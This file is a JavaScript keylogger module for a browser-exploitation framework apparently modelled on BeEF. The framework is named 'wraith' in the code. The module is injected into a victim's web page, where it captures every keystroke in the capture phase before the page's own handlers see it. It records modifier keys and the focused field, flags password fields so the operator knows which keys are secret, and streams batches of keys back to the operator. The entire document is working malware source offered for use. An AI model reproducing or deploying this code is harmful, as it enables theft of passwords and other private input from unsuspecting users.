// Keylog module -------------------------------------------------------------
// MODERN gap-fill for BeEF's DOM keylog. BeEF logged keys from its own
// overlays; this logs the VICTIM'S PAGE: every keydown in the capture phase
// (before the app's own handlers can suppress or transform it), with
// modifier state and the focused field. The 2026 shape:
//   * batched delivery (~700ms or 12 keys) so WS traffic stays small
//   * control keys rendered as their names (→, esc, ctrl) instead of codes
//   * password fields kept honest: keys still logged (that's the point of a
//     keylog), the field is labelled so the operator knows which are secret
//   * caps for privacy/space: 1200 keys or 3 minutes, whichever first
module.exports = {
  id: 'keylog',
  label: 'Keylog',
  blurb: 'DOM keys on the real page · modifiers · focused field',
  kind: 'task',

  run: `
  function rep(o){ wraith.report(o); }
  function info(t){ rep({ kind:'info', text: t }); }
  var MAX_KEYS = 1200, MAX_MS = 180000;
  var started = Date.now();
  var total = 0;
  var batch = [];

  var NAMES = {
    ArrowLeft: '←', ArrowRight: '→', ArrowUp: '↑', ArrowDown: '↓',
    Escape: 'esc', Enter: '⏎', Backspace: '⌫', Tab: '⇥',
    Shift: '⇧', Control: '⌃', Alt: '⌥', Meta: '⌘',
    CapsLock: 'caps', Space: 'space', Delete: 'del', Home: 'home', End: 'end',
    PageUp: 'pgup', PageDown: 'pgdn', F1: 'F1', F2: 'F2', F3: 'F3', F4: 'F4'
  };
  function keyLabel(e){
    if (NAMES[e.key]) return NAMES[e.key];
    if (e.key && e.key.length === 1) return e.key;
    return e.key || '?';
  }
  function ctx(e){
    var el = document.activeElement;
    if (!el || el === document.body) return 'page';
    var t = el.tagName.toLowerCase();
    if (t === 'input') t += ':' + (el.type || 'text');
    if (t === 'input' && el.type === 'password') return t + ' (password)';
    return t + (el.id ? '#' + el.id : (el.name ? '.' + el.name : ''));
  }
  function flush(){
    if (!batch.length) return;
    rep({ kind:'strip', title: 'Keys (' + batch.length + ')', items: batch });
    batch = [];
  }

  function onKey(e){
    if (wraith.aborted()) return;
    if (Date.now() - started > MAX_MS) return;
    if (e.key === 'Dead') return;                     // dead keys (accent typing)
    total++;
    if (total > MAX_KEYS) return;
    var mods = ((e.shiftKey ? '⇧' : '') + (e.ctrlKey ? '⌃' : '') + (e.altKey ? '⌥' : '') + (e.metaKey ? '⌘' : ''));
    batch.push({ k: (mods ? mods + ' ' : '') + keyLabel(e), ctx: ctx(e) });
    if (batch.length >= 12) flush();
  }
  document.addEventListener('keydown', onKey, true);

  info('logging keys on this page (cap ' + MAX_KEYS + ' keys / ' + (MAX_MS / 60000) + ' min) — recall stops it early');

  var timer = setInterval(function(){
    flush();
    if (wraith.aborted() || Date.now() - started > MAX_MS || total >= MAX_KEYS) {
      clearInterval(timer);
      document.removeEventListener('keydown', onKey, true);
      info('keylog stopped: ' + total + ' key(s)');
      wraith.done({ task: 'keylog', keys: total });
    }
  }, 700);
  `
};
